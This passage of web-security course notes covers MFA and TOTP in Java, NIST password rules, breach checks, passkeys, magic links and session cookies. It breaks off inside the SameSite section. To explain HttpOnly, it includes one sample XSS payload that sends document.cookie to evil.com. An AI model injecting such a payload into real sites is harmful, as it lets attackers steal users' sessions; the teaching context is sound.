### TOTP Implementation in Java

```java
// Using the 'com.warrenstrange:googleauth' library
// Maven: com.warrenstrange:googleauth:1.5.0

import com.warrenstrange.googleauth.GoogleAuthenticator;
import com.warrenstrange.googleauth.GoogleAuthenticatorKey;
import com.warrenstrange.googleauth.GoogleAuthenticatorQRGenerator;

@Service
public class TotpService {
    
    private final GoogleAuthenticator gAuth = new GoogleAuthenticator();
    private final UserRepository userRepository;
    
    /**
     * Enable TOTP for a user - returns QR code URL
     */
    public TotpSetupResponse enableTotp(Long userId) {
        User user = userRepository.findById(userId)
            .orElseThrow(() -> new UserNotFoundException(userId));
        
        // Generate secret key
        GoogleAuthenticatorKey key = gAuth.createCredentials();
        String secret = key.getKey();  // e.g., "JBSWY3DPEHPK3PXP"
        
        // Store secret (ENCRYPTED!) in database
        user.setTotpSecret(encryptionService.encrypt(secret));
        user.setTotpEnabled(false);  // Not enabled until verified
        userRepository.save(user);
        
        // Generate QR code URL for authenticator app
        String qrCodeUrl = GoogleAuthenticatorQRGenerator.getOtpAuthTotpURL(
            "MyApp",           // Issuer (your app name)
            user.getEmail(),   // Account name
            key                // Contains the secret
        );
        
        // Also provide manual entry option
        return new TotpSetupResponse(qrCodeUrl, secret);
    }
    
    /**
     * Verify TOTP code and enable MFA
     */
    public boolean verifyAndEnableTotp(Long userId, int code) {
        User user = userRepository.findById(userId)
            .orElseThrow(() -> new UserNotFoundException(userId));
        
        String secret = encryptionService.decrypt(user.getTotpSecret());
        
        // Verify the code
        boolean valid = gAuth.authorize(secret, code);
        
        if (valid) {
            user.setTotpEnabled(true);
            userRepository.save(user);
            
            // Generate backup codes
            generateBackupCodes(user);
        }
        
        return valid;
    }
    
    /**
     * Verify TOTP during login
     */
    public boolean verifyTotp(Long userId, int code) {
        User user = userRepository.findById(userId)
            .orElseThrow(() -> new UserNotFoundException(userId));
        
        if (!user.isTotpEnabled()) {
            throw new TotpNotEnabledException();
        }
        
        String secret = encryptionService.decrypt(user.getTotpSecret());
        return gAuth.authorize(secret, code);
    }
    
    /**
     * Generate one-time backup codes (store hashed!)
     */
    private void generateBackupCodes(User user) {
        List<String> codes = new ArrayList<>();
        SecureRandom random = new SecureRandom();
        
        for (int i = 0; i < 10; i++) {
            // Generate 8-character alphanumeric code
            String code = String.format("%08d", random.nextInt(100000000));
            codes.add(code);
            
            // Store HASHED (these are like passwords!)
            BackupCode backupCode = new BackupCode();
            backupCode.setUser(user);
            backupCode.setCodeHash(passwordEncoder.encode(code));
            backupCode.setUsed(false);
            backupCodeRepository.save(backupCode);
        }
        
        // Show codes to user ONCE (they must save them)
        // After this, we only have hashes
    }
}
```

### Hardware Security Keys (FIDO2/WebAuthn)
```
┌─────────────────────────────────────────────────────────────────────────┐
│                  HARDWARE SECURITY KEYS (✅✅ STRONGEST)                │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Devices: YubiKey, Google Titan, Feitian, SoloKeys                      │
│  Protocols: FIDO2 / WebAuthn (modern), U2F (older)                      │
│                                                                         │
│  HOW IT WORKS:                                                          │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  Registration:                                                  │    │
│  │  1. Server sends challenge (random bytes)                       │    │
│  │  2. Security key generates NEW key pair for this site           │    │
│  │  3. Key signs challenge with private key                        │    │
│  │  4. Server stores public key                                    │    │
│  │                                                                 │    │
│  │  Login:                                                         │    │
│  │  1. Server sends challenge                                      │    │
│  │  2. User touches security key                                   │    │
│  │  3. Key signs challenge with private key                        │    │
│  │  4. Server verifies signature with stored public key            │    │
│  │                                                                 │    │
│  │  CRITICAL: Key checks ORIGIN (domain)!                          │    │
│  │  Phishing site can't use the credential - wrong origin!         │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│  WHY IT'S STRONGEST:                                                    │
│  • PHISHING RESISTANT: Key verifies the actual domain                   │
│  • No shared secrets: Only public key on server                         │
│  • Physical presence: Must touch/tap the device                         │
│  • No network: Works offline, no SMS/internet needed                    │
│                                                                         │
│  GOOGLE'S EXPERIENCE:                                                   │
│  After deploying security keys to 85,000+ employees:                    │
│  "Zero successful phishing attacks" - Google Security Blog, 2018        │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### MFA Method Comparison
```
┌───────────────┬───────────┬────────────┬────────────┬──────────────────┐
│ Method        │ Phishing  │ SIM Swap   │ Ease of    │ Cost             │
│               │ Resistant │ Resistant  │ Use        │                  │
├───────────────┼───────────┼────────────┼────────────┼──────────────────┤
│ SMS OTP       │    ❌     │    ❌      │    ✅✅   │ Free             │
├───────────────┼───────────┼────────────┼────────────┼──────────────────┤
│ Email OTP     │    ❌     │    ✅      │    ✅✅   │ Free             │
├───────────────┼───────────┼────────────┼────────────┼──────────────────┤
│ TOTP App      │    ❌     │    ✅      │    ✅     │ Free             │
├───────────────┼───────────┼────────────┼────────────┼──────────────────┤
│ Push Notify   │    ⚠️     │    ✅      │    ✅✅   │ Free/Paid        │
├───────────────┼───────────┼────────────┼────────────┼──────────────────┤
│ Hardware Key  │    ✅     │    ✅      │    ✅     │ $25-50 per key   │
├───────────────┼───────────┼────────────┼────────────┼──────────────────┤
│ Passkeys      │    ✅     │    ✅      │    ✅✅   │ Free             │
└───────────────┴───────────┴────────────┴────────────┴──────────────────┘
```

RECOMMENDATION BY USE CASE:
- Consumer apps: TOTP or Passkeys
- Enterprise: Hardware keys for admins, TOTP for others
- High-security: Hardware keys mandatory
- Legacy/compatibility: SMS (if nothing else works)

---

## 4. PASSWORD POLICIES - NIST 2024 Guidelines

### The Old Way (WRONG!) ❌
```
OLD PASSWORD POLICIES (pre-2017) - DON'T DO THIS:

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  ❌ "Password must contain:"                                            │
│     • Uppercase letter                                                  │
│     • Lowercase letter                                                  │
│     • Number                                                            │
│     • Special character (!@#$%^&*)                                      │
│     • Minimum 8 characters                                              │
│     • Change every 90 days                                              │
│     • Cannot reuse last 10 passwords                                    │
│                                                                         │
│  RESULT:                                                                │
│  • Users create: "Password1!" → "Password2!" → "Password3!"             │
│  • Or: "P@ssw0rd" "Summer2024!" "Company123!"                           │
│  • Predictable patterns that attackers know                             │
│  • Users write passwords on sticky notes                                │
│  • Frequent resets increase help desk costs                             │
│                                                                         │
│  RESEARCH SHOWED: Complex rules DON'T improve security!                 │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### The New Way (NIST SP 800-63B) ✅
```
MODERN PASSWORD POLICIES (NIST 2017, updated 2024):

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  ✅ DO:                                                                 │
│                                                                         │
│  • Minimum 8 characters (NIST), 12-15 recommended                       │
│  • Maximum 64+ characters (allow passphrases!)                          │
│  • Allow ALL printable characters including spaces                      │
│  • Allow Unicode (emoji passwords are fine: "🔐MyD0g🐕!")               │
│  • Check against breached password lists (HIBP)                         │
│  • Check against common passwords (password, 123456, qwerty)            │
│  • Check against context-specific words (company name, username)        │
│  • Allow paste into password fields (password managers!)                │
│  • Show password strength meter                                         │
│  • Offer "show password" toggle                                         │
│                                                                         │
│  ❌ DON'T:                                                              │
│                                                                         │
│  • Require specific character types                                     │
│  • Force periodic password changes (unless compromised)                 │
│  • Use password hints or security questions                             │
│  • Truncate passwords                                                   │
│  • Block paste in password fields                                       │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Why Length > Complexity
```
ENTROPY COMPARISON:

Password: "P@ssw0rd"
- 8 characters
- Looks "complex" but is predictable
- In every password cracking dictionary
- Cracked in: SECONDS

Passphrase: "correct horse battery staple"
- 28 characters
- Easy to remember
- High entropy (random word combination)
- Cracked in: CENTURIES

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  MATH:                                                                  │
│                                                                         │
│  "P@ssw0rd" (8 chars, ~95 possible each)                                │
│  Theoretical: 95^8 = 6.6 quadrillion combinations                       │
│  Reality: It's in dictionary lists, cracked instantly                   │
│                                                                         │
│  "correct horse battery staple" (4 random words from 7,776 word list)   │
│  Combinations: 7,776^4 = 3.6 quadrillion combinations                   │
│  Reality: NOT in dictionaries, actually requires brute force            │
│                                                                         │
│  SAME theoretical strength, but passphrase is:                          │
│  • Easier to remember                                                   │
│  • Harder to crack in practice                                          │
│  • Less likely to be written down                                       │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Implementing Modern Password Validation



```java
@Service
public class PasswordPolicyService {
    
    private static final int MIN_LENGTH = 12;
    private static final int MAX_LENGTH = 128;
    
    private final PwnedPasswordsClient pwnedClient;  // HIBP API
    private final Set<String> commonPasswords;        // Top 100k passwords
    
    /**
     * Validate password against NIST guidelines
     */
    public PasswordValidationResult validate(String password, User user) {
        List<String> errors = new ArrayList<>();
        
        // Length check
        if (password.length() < MIN_LENGTH) {
            errors.add("Password must be at least " + MIN_LENGTH + " characters");
        }
        if (password.length() > MAX_LENGTH) {
            errors.add("Password cannot exceed " + MAX_LENGTH + " characters");
        }
        
        // Context-specific check (username, email, company name)
        String lowerPassword = password.toLowerCase();
        if (user.getUsername() != null && 
            lowerPassword.contains(user.getUsername().toLowerCase())) {
            errors.add("Password cannot contain your username");
        }
        if (user.getEmail() != null) {
            String emailPrefix = user.getEmail().split("@")[0].toLowerCase();
            if (lowerPassword.contains(emailPrefix)) {
                errors.add("Password cannot contain your email");
            }
        }
        
        // Common password check
        if (commonPasswords.contains(lowerPassword)) {
            errors.add("This password is too common. Please choose a different one");
        }
        
        // Breached password check (async in production)
        if (pwnedClient.isPasswordBreached(password)) {
            errors.add("This password has appeared in a data breach. " +
                       "Please choose a different one");
        }
        
        // Repetitive/sequential patterns
        if (hasRepetitivePattern(password)) {
            errors.add("Password cannot be a repetitive pattern like 'aaaaaa' or '123123'");
        }
        
        return new PasswordValidationResult(errors.isEmpty(), errors);
    }
    
    private boolean hasRepetitivePattern(String password) {
        // Check for repeated characters: "aaaaaaa"
        if (password.matches("^(.)\\1+$")) return true;
        
        // Check for sequential: "123456", "abcdef"
        if (isSequential(password)) return true;
        
        // Check for repeated patterns: "abcabc"
        for (int len = 1; len <= password.length() / 2; len++) {
            String pattern = password.substring(0, len);
            String repeated = pattern.repeat(password.length() / len);
            if (password.startsWith(repeated)) return true;
        }
        
        return false;
    }
    
    private boolean isSequential(String password) {
        if (password.length() < 4) return false;
        
        boolean allIncreasing = true;
        boolean allDecreasing = true;
        
        for (int i = 1; i < password.length(); i++) {
            int diff = password.charAt(i) - password.charAt(i - 1);
            if (diff != 1) allIncreasing = false;
            if (diff != -1) allDecreasing = false;
        }
        
        return allIncreasing || allDecreasing;
    }
}
```

### Have I Been ``Pwned`` Integration


```java
@Service
public class PwnedPasswordsClient {
    
    private final RestTemplate restTemplate;
    
    /**
     * Check if password appears in breaches using k-Anonymity model
     * 
     * We don't send the actual password!
     * 1. Hash password with SHA-1
     * 2. Send first 5 characters to API
     * 3. API returns all hashes starting with those 5 chars
     * 4. We check locally if our full hash is in the list
     */
    public boolean isPasswordBreached(String password) {
        try {
            // Hash the password
            String sha1Hash = DigestUtils.sha1Hex(password).toUpperCase();
            String prefix = sha1Hash.substring(0, 5);   // First 5 chars
            String suffix = sha1Hash.substring(5);       // Rest of hash
            
            // Query API with prefix only (k-Anonymity)
            String url = "https://api.pwnedpasswords.com/range/" + prefix;
            String response = restTemplate.getForObject(url, String.class);
            
            // Check if our suffix is in the response
            // Response format: "SUFFIX:COUNT\r\nSUFFIX:COUNT\r\n..."
            for (String line : response.split("\r\n")) {
                String[] parts = line.split(":");
                if (parts[0].equals(suffix)) {
                    int count = Integer.parseInt(parts[1]);
                    log.warn("Password found in {} breaches", count);
                    return true;
                }
            }
            
            return false;
            
        } catch (Exception e) {
            log.error("Error checking HIBP", e);
            return false;  // Fail open (don't block registration if API is down)
        }
    }
}
```

---

## 5. PASSWORDLESS AUTHENTICATION

### The Problem with Passwords
```
┌─────────────────────────────────────────────────────────────────────────┐
│                    WHY PASSWORDS ARE PROBLEMATIC                        │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  FOR USERS:                                                             │
│  • Average person has 100+ online accounts                              │
│  • Can't remember unique strong passwords for each                      │
│  • Password manager adoption is still low                               │
│  • Forgotten password = friction = lost customers                       │
│                                                                         │
│  FOR SECURITY:                                                          │
│  • 81% of breaches involve weak/stolen passwords (Verizon DBIR)         │
│  • Phishing attacks steal passwords easily                              │
│  • Credential stuffing: leaked passwords tried everywhere               │
│  • Password spraying: common passwords tried on many accounts           │
│                                                                         │
│  SOLUTION: Eliminate passwords entirely!                                │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### WebAuthn / Passkeys
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      PASSKEYS (The Future)                              │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Passkeys = WebAuthn credentials synced across devices                  │
│  Supported by: Apple, Google, Microsoft (2022+)                         │
│                                                                         │
│  HOW IT WORKS:                                                          │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │                                                                 │   │
│  │  Registration:                                                  │   │
│  │  1. User clicks "Create Passkey"                                │   │
│  │  2. Device prompts for biometric (Face ID / fingerprint)        │   │
│  │  3. Device creates key pair for this site                       │   │
│  │  4. Public key sent to server                                   │   │
│  │  5. Private key stored in device's secure enclave               │   │
│  │  6. Passkey synced to user's cloud (iCloud, Google Password Mgr)│   │
│  │                                                                 │   │
│  │  Login:                                                         │   │
│  │  1. User clicks "Sign in with Passkey"                          │   │
│  │  2. Device prompts for biometric                                │   │
│  │  3. Device signs challenge with private key                     │   │
│  │  4. Server verifies with stored public key                      │   │
│  │  5. User is logged in!                                          │   │
│  │                                                                 │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
│  USER EXPERIENCE:                                                       │
│  • No password to create or remember                                    │
│  • Just use fingerprint or face                                         │
│  • Works across all devices (synced)                                    │
│  • Can use phone to sign in on laptop (cross-device)                    │
│                                                                         │
│  SECURITY:                                                              │
│  • Phishing resistant (origin bound)                                    │
│  • No shared secrets                                                    │
│  • Private key never leaves device                                      │
│  • Biometric is local verification only                                 │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Passkey Flow Diagram
```
REGISTRATION:

┌──────────┐                    ┌──────────┐                    ┌──────────┐
│  USER    │                    │ BROWSER  │                    │  SERVER  │
└────┬─────┘                    └────┬─────┘                    └────┬─────┘
     │                               │                               │
     │  Click "Create Passkey"       │                               │
     │──────────────────────────────►│                               │
     │                               │    Request challenge          │
     │                               │──────────────────────────────►│
     │                               │                               │
     │                               │◄────── Challenge + options ───│
     │                               │                               │
     │◄─── Prompt: Use Face ID? ─────│                               │
     │                               │                               │
     │──── [User approves] ─────────►│                               │
     │                               │                               │
     │     Device creates key pair   │                               │
     │     Signs challenge           │                               │
     │                               │                               │
     │                               │─── Public key + signed resp ─►│
     │                               │                               │
     │                               │            Store public key   │
     │                               │                               │
     │                               │◄────────── Success ───────────│
     │◄─── "Passkey created!" ───────│                               │


AUTHENTICATION:

┌──────────┐                    ┌──────────┐                    ┌──────────┐
│  USER    │                    │ BROWSER  │                    │  SERVER  │
└────┬─────┘                    └────┬─────┘                    └────┬─────┘
     │                               │                               │
     │  Click "Sign in"              │                               │
     │──────────────────────────────►│    Request challenge          │
     │                               │──────────────────────────────►│
     │                               │                               │
     │                               │◄────── Challenge ─────────────│
     │                               │                               │
     │◄─── Prompt: Use Face ID? ─────│                               │
     │                               │                               │
     │──── [User approves] ─────────►│                               │
     │                               │                               │
     │     Device signs challenge    │                               │
     │     with private key          │                               │
     │                               │                               │
     │                               │───── Signed response ────────►│
     │                               │                               │
     │                               │      Verify with public key   │
     │                               │                               │
     │                               │◄────── Auth token ────────────│
     │◄───── "Welcome back!" ────────│                               │
```

### Magic Links (Email-Based Passwordless)
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      MAGIC LINKS (Simple Passwordless)                  │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  FLOW:                                                                  │
│  1. User enters email                                                   │
│  2. Server generates secure random token                                │
│  3. Server sends email with link: https://app.com/auth?token=abc123    │
│  4. User clicks link                                                    │
│  5. Server validates token, creates session                             │
│                                                                         │
│  IMPLEMENTATION:                                                        │
│                                                                         │
│  @Service                                                               │
│  public class MagicLinkService {                                        │
│                                                                         │
│      public void sendMagicLink(String email) {                          │
│          User user = userRepository.findByEmail(email)                  │
│              .orElseThrow();                                            │
│                                                                         │
│          // Generate secure token                                       │
│          String token = generateSecureToken();  // 32+ bytes, Base64   │
│                                                                         │
│          // Store with expiration (15 minutes)                          │
│          MagicLink link = new MagicLink();                              │
│          link.setToken(hashToken(token));  // Store HASHED!            │
│          link.setUserId(user.getId());                                  │
│          link.setExpiresAt(Instant.now().plusMinutes(15));             │
│          link.setUsed(false);                                           │
│          magicLinkRepository.save(link);                                │
│                                                                         │
│          // Send email                                                  │
│          String url = "https://app.com/auth/magic?token=" + token;     │
│          emailService.send(email, "Sign in to App", url);              │
│      }                                                                  │
│                                                                         │
│      public Authentication verifyMagicLink(String token) {              │
│          String hashedToken = hashToken(token);                         │
│                                                                         │
│          MagicLink link = magicLinkRepository                           │
│              .findByTokenAndUsedFalse(hashedToken)                      │
│              .orElseThrow(() -> new InvalidTokenException());           │
│                                                                         │
│          if (link.getExpiresAt().isBefore(Instant.now())) {            │
│              throw new TokenExpiredException();                         │
│          }                                                              │
│                                                                         │
│          // Mark as used (one-time use!)                                │
│          link.setUsed(true);                                            │
│          magicLinkRepository.save(link);                                │
│                                                                         │
│          // Create session                                              │
│          User user = userRepository.findById(link.getUserId()).get();  │
│          return createAuthentication(user);                             │
│      }                                                                  │
│  }                                                                      │
│                                                                         │
│  SECURITY CONSIDERATIONS:                                               │
│  • Token must be cryptographically random (SecureRandom)                │
│  • Store token HASHED in database                                       │
│  • Short expiration (15-30 minutes)                                     │
│  • One-time use only                                                    │
│  • Rate limit requests per email                                        │
│  • Email security becomes critical!                                     │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 6. BIOMETRIC AUTHENTICATION
```
┌─────────────────────────────────────────────────────────────────────────┐
│                    BIOMETRICS - IMPORTANT NUANCES                       │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  COMMON MISCONCEPTION:                                                  │
│  "My fingerprint is my password"                                        │
│                                                                         │
│  REALITY:                                                               │
│  Biometric is LOCAL VERIFICATION, not authentication to server!        │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │                                                                 │   │
│  │  WHAT ACTUALLY HAPPENS (WebAuthn/Passkeys):                     │   │
│  │                                                                 │   │
│  │  1. Server sends challenge                                      │   │
│  │  2. Device says "Verify yourself to use the private key"        │   │
│  │  3. User provides fingerprint/face (LOCAL check)                │   │
│  │  4. Device unlocks private key in secure enclave                │   │
│  │  5. Device signs challenge with private key                     │   │
│  │  6. Signature sent to server (NOT the biometric!)               │   │
│  │                                                                 │   │
│  │  Your fingerprint NEVER leaves your device!                     │   │
│  │  Server never sees biometric data!                              │   │
│  │                                                                 │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
│  BIOMETRIC CONSIDERATIONS:                                              │
│                                                                         │
│  ✅ ADVANTAGES:                                                         │
│  • Convenient (always with you)                                         │
│  • Hard to share or delegate                                            │
│  • Fast authentication                                                  │
│                                                                         │
│  ❌ DISADVANTAGES:                                                      │
│  • CANNOT BE CHANGED if compromised                                     │
│  • False acceptance/rejection rates                                     │
│  • Privacy concerns (government surveillance)                           │
│  • Can be coerced (forced to unlock)                                    │
│  • Spoofing possible (photos, fingerprint molds)                        │
│                                                                         │
│  BEST PRACTICE:                                                         │
│  Use biometrics as LOCAL unlock, not as the authentication itself.      │
│  Biometric + cryptographic key = secure                                 │
│  Biometric alone = problematic                                          │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

---

## 7. AUTHENTICATION FLOW BEST PRACTICES

```java
@RestController
@RequestMapping("/api/auth")
public class AuthController {
    
    private final AuthenticationService authService;
    private final RateLimiter rateLimiter;
    
    /**
     * Complete login flow with MFA support
     */
    @PostMapping("/login")
    public ResponseEntity<?> login(
            @Valid @RequestBody LoginRequest request,
            HttpServletRequest httpRequest) {
        
        String clientIp = getClientIp(httpRequest);
        
        // Rate limiting by IP and username
        if (!rateLimiter.tryAcquire(clientIp, request.getUsername())) {
            return ResponseEntity.status(429)
                .body(new ErrorResponse("Too many login attempts. Try again later."));
        }
        
        try {
            // Step 1: Verify credentials
            AuthResult result = authService.authenticate(
                request.getUsername(), 
                request.getPassword()
            );
            
            if (!result.isSuccess()) {
                // Don't reveal if username exists
                return ResponseEntity.status(401)
                    .body(new ErrorResponse("Invalid credentials"));
            }
            
            User user = result.getUser();
            
            // Step 2: Check if MFA is required
            if (user.isMfaEnabled()) {
                // Return partial token, require MFA completion
                String mfaToken = authService.createMfaToken(user);
                return ResponseEntity.ok(new MfaRequiredResponse(mfaToken, user.getMfaType()));
            }
            
            // Step 3: Create session/token
            TokenResponse tokens = authService.createTokens(user);
            
            // Audit log
            auditLog.log("LOGIN_SUCCESS", user.getId(), clientIp);
            
            return ResponseEntity.ok(tokens);
            
        } catch (AccountLockedException e) {
            return ResponseEntity.status(423)
                .body(new ErrorResponse("Account locked. Contact support."));
        }
    }
    
    /**
     * MFA verification step
     */
    @PostMapping("/mfa/verify")
    public ResponseEntity<?> verifyMfa(
            @Valid @RequestBody MfaVerifyRequest request,
            HttpServletRequest httpRequest) {
        
        String clientIp = getClientIp(httpRequest);
        
        try {
            // Validate MFA token
            MfaSession session = authService.validateMfaToken(request.getMfaToken());
            
            // Verify MFA code
            boolean valid = switch (session.getMfaType()) {
                case TOTP -> totpService.verify(session.getUserId(), request.getCode());
                case SMS -> smsService.verify(session.getUserId(), request.getCode());
                case HARDWARE_KEY -> webAuthnService.verify(session.getUserId(), request.getAssertion());
                default -> throw new UnsupportedMfaTypeException();
            };
            
            if (!valid) {
                auditLog.log("MFA_FAILED", session.getUserId(), clientIp);
                return ResponseEntity.status(401)
                    .body(new ErrorResponse("Invalid verification code"));
            }
            
            // MFA passed - create full session
            User user = userRepository.findById(session.getUserId()).get();
            TokenResponse tokens = authService.createTokens(user);
            
            auditLog.log("MFA_SUCCESS", user.getId(), clientIp);
            
            return ResponseEntity.ok(tokens);
            
        } catch (InvalidMfaTokenException e) {
            return ResponseEntity.status(401)
                .body(new ErrorResponse("Invalid or expired MFA session"));
        }
    }
    
    /**
     * Logout - invalidate tokens
     */
    @PostMapping("/logout")
    @PreAuthorize("isAuthenticated()")
    public ResponseEntity<?> logout(
            @RequestHeader("Authorization") String authHeader,
            @AuthenticationPrincipal UserDetails user) {
        
        String token = authHeader.replace("Bearer ", "");
        authService.invalidateToken(token);
        
        auditLog.log("LOGOUT", user.getUsername());
        
        return ResponseEntity.ok().build();
    }
}
```

---

## ✅ SECURITY CHECKLIST FOR SESSION 5
```
□ Understand: Authentication ≠ Authorization
□ Implement MFA (TOTP minimum, hardware keys for high-security)
□ Follow NIST password guidelines (length > complexity)
□ Check passwords against breach lists (HIBP)
□ Rate limit authentication attempts
□ Implement account lockout with progressive delays
□ Don't reveal if username exists (prevent enumeration)
□ Log all authentication events
□ Use constant-time comparisons
□ Consider passwordless options for new projects
□ Biometrics for local unlock, not server authentication
```

---

## 🚫 COMMON MISTAKES
```
1. "We require special characters, that's secure enough"
   → Complexity rules don't help. Length and breach checking do.

2. "SMS OTP is two-factor authentication, we're safe"
   → SMS is weakest MFA. SIM swapping is real. Use TOTP or hardware keys.

3. "Biometric authentication sends fingerprint to server"
   → NO! Biometric is local unlock. Private key signs the challenge.

4. "We force password changes every 90 days"
   → NIST says DON'T. Only force change on suspected compromise.

5. "401 means unauthorized"
   → Confusing terminology. 401 = unauthenticated. 403 = unauthorized.

6. "Password reset questions add security"
   → Security questions are easily researched. Don't use them.

7. "We hash the TOTP secret with the password hash"
   → TOTP secret needs to be readable for code generation. Encrypt, don't hash.
```

---


## SESSION 5 COMPLETE

**Key Takeaways:**
- Authentication (prove who you are) ≠ Authorization (what you can do)
- Three factors: Something you Know, Have, Are
- MFA dramatically reduces account takeover - implement it!
- NIST 2024: Length > Complexity, no forced rotation
- Passkeys are the future - phishing resistant, convenient
- Biometrics are local verification, not server authentication

# SESSION 6: SESSION-BASED AUTHENTICATION Stateful Authentication - Cookies, Sessions & Their Vulnerabilities

## 1. WHY SESSIONS EXIST - HTTP is Stateless

```
THE PROBLEM:

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  HTTP is STATELESS - server doesn't remember previous requests          │
│                                                                         │
│  Request 1: POST /login (username=deniz, password=****)                 │
│  Response:  "Login successful!"                                         │
│                                                                         │
│  Request 2: GET /dashboard                                              │
│  Response:  "Who are you? Please login."  😕                            │
│                                                                         │
│  Server has NO MEMORY of Request 1 when processing Request 2!           │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘


THE SOLUTION: Sessions

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  Request 1: POST /login (username=deniz, password=****)                 │
│  Server:    Creates session, stores: {userId: 123, role: "USER"}        │
│             Generates session ID: "abc123xyz"                           │
│  Response:  Set-Cookie: JSESSIONID=abc123xyz                            │
│                                                                         │
│  Request 2: GET /dashboard                                              │
│             Cookie: JSESSIONID=abc123xyz                                │
│  Server:    Looks up "abc123xyz" → finds {userId: 123, role: "USER"}    │
│  Response:  "Welcome back, Deniz!"  ✅                                  │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Session Architecture

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      SESSION-BASED AUTHENTICATION                       │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│   CLIENT (Browser)                         SERVER                       │
│   ┌─────────────────┐                     ┌─────────────────────────┐  │
│   │                 │                     │                         │  │
│   │  Cookie:        │                     │  Session Store:         │  │
│   │  JSESSIONID=    │────── matches ─────►│  ┌───────────────────┐  │  │
│   │  "abc123xyz"    │                     │  │ "abc123xyz" → {   │  │  │
│   │                 │                     │  │   userId: 123,    │  │  │
│   │  (Just an ID,   │                     │  │   role: "USER",   │  │  │
│   │   no data)      │                     │  │   createdAt: ..., │  │  │
│   │                 │                     │  │   lastAccess: ... │  │  │
│   └─────────────────┘                     │  │ }                 │  │  │
│                                           │  └───────────────────┘  │  │
│                                           │                         │  │
│                                           │  Session data lives     │  │
│                                           │  on SERVER, not client  │  │
│                                           └─────────────────────────┘  │
│                                                                         │
│   KEY INSIGHT:                                                          │
│   • Client only holds the SESSION ID (like a coat check ticket)         │
│   • Server holds all the actual DATA (like the actual coat)             │
│   • This is STATEFUL - server must maintain state                       │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---
## 2. HTTP COOKIES - Deep Dive

### Cookie Basics

```
HTTP COOKIE ANATOMY:

Set-Cookie: JSESSIONID=abc123xyz; Path=/; HttpOnly; Secure; SameSite=Strict; Max-Age=3600
            └───────┬────────────┘ └──┬─┘  └───┬──┘  └──┬─┘  └─────┬─────┘  └────┬────┘
                    │                 │        │        │          │             │
              Name=Value            Path    HttpOnly  Secure   SameSite      Expiry


COOKIE FLOW:

┌──────────┐                                              ┌──────────┐
│  CLIENT  │                                              │  SERVER  │
└────┬─────┘                                              └────┬─────┘
     │                                                         │
     │  1. POST /login                                         │
     │────────────────────────────────────────────────────────►│
     │                                                         │
     │  2. HTTP/1.1 200 OK                                     │
     │     Set-Cookie: JSESSIONID=abc123; HttpOnly; Secure     │
     │◄────────────────────────────────────────────────────────│
     │                                                         │
     │     Browser automatically stores cookie                 │
     │                                                         │
     │  3. GET /api/data                                       │
     │     Cookie: JSESSIONID=abc123                           │
     │────────────────────────────────────────────────────────►│
     │                                                         │
     │     Browser automatically sends cookie on every request │
     │     to same domain                                      │
```

### Cookie Security Attributes

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      COOKIE SECURITY ATTRIBUTES                         │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  HttpOnly                                                       │   │
│  ├─────────────────────────────────────────────────────────────────┤   │
│  │                                                                 │   │
│  │  WITHOUT HttpOnly:                                              │   │
│  │  <script>                                                       │   │
│  │    // Attacker's XSS payload                                    │   │
│  │    fetch('https://evil.com/steal?cookie=' + document.cookie);   │   │
│  │  </script>                                                      │   │
│  │  → Session stolen! 😱                                           │   │
│  │                                                                 │   │
│  │  WITH HttpOnly:                                                 │   │
│  │  <script>                                                       │   │
│  │    console.log(document.cookie);  // JSESSIONID not visible!   │   │
│  │  </script>                                                      │   │
│  │  → JavaScript cannot access the cookie ✅                       │   │
│  │                                                                 │   │
│  │  RULE: ALWAYS set HttpOnly for session cookies                  │   │
│  │                                                                 │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  Secure                                                         │   │
│  ├─────────────────────────────────────────────────────────────────┤   │
│  │                                                                 │   │
│  │  WITHOUT Secure:                                                │   │
│  │  Cookie sent over HTTP and HTTPS                                │   │
│  │  → Attacker on same WiFi intercepts HTTP traffic                │   │
│  │  → Session stolen! (Firesheep attack)                           │   │
│  │                                                                 │   │
│  │  WITH Secure:                                                   │   │
│  │  Cookie ONLY sent over HTTPS                                    │   │
│  │  → Even if HTTP request happens, cookie not included            │   │
│  │                                                                 │   │
│  │  RULE: ALWAYS set Secure in production                          │   │
│  │        (can skip in localhost for development)                  │   │
│  │                                                                 │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  SameSite                                                       │   │
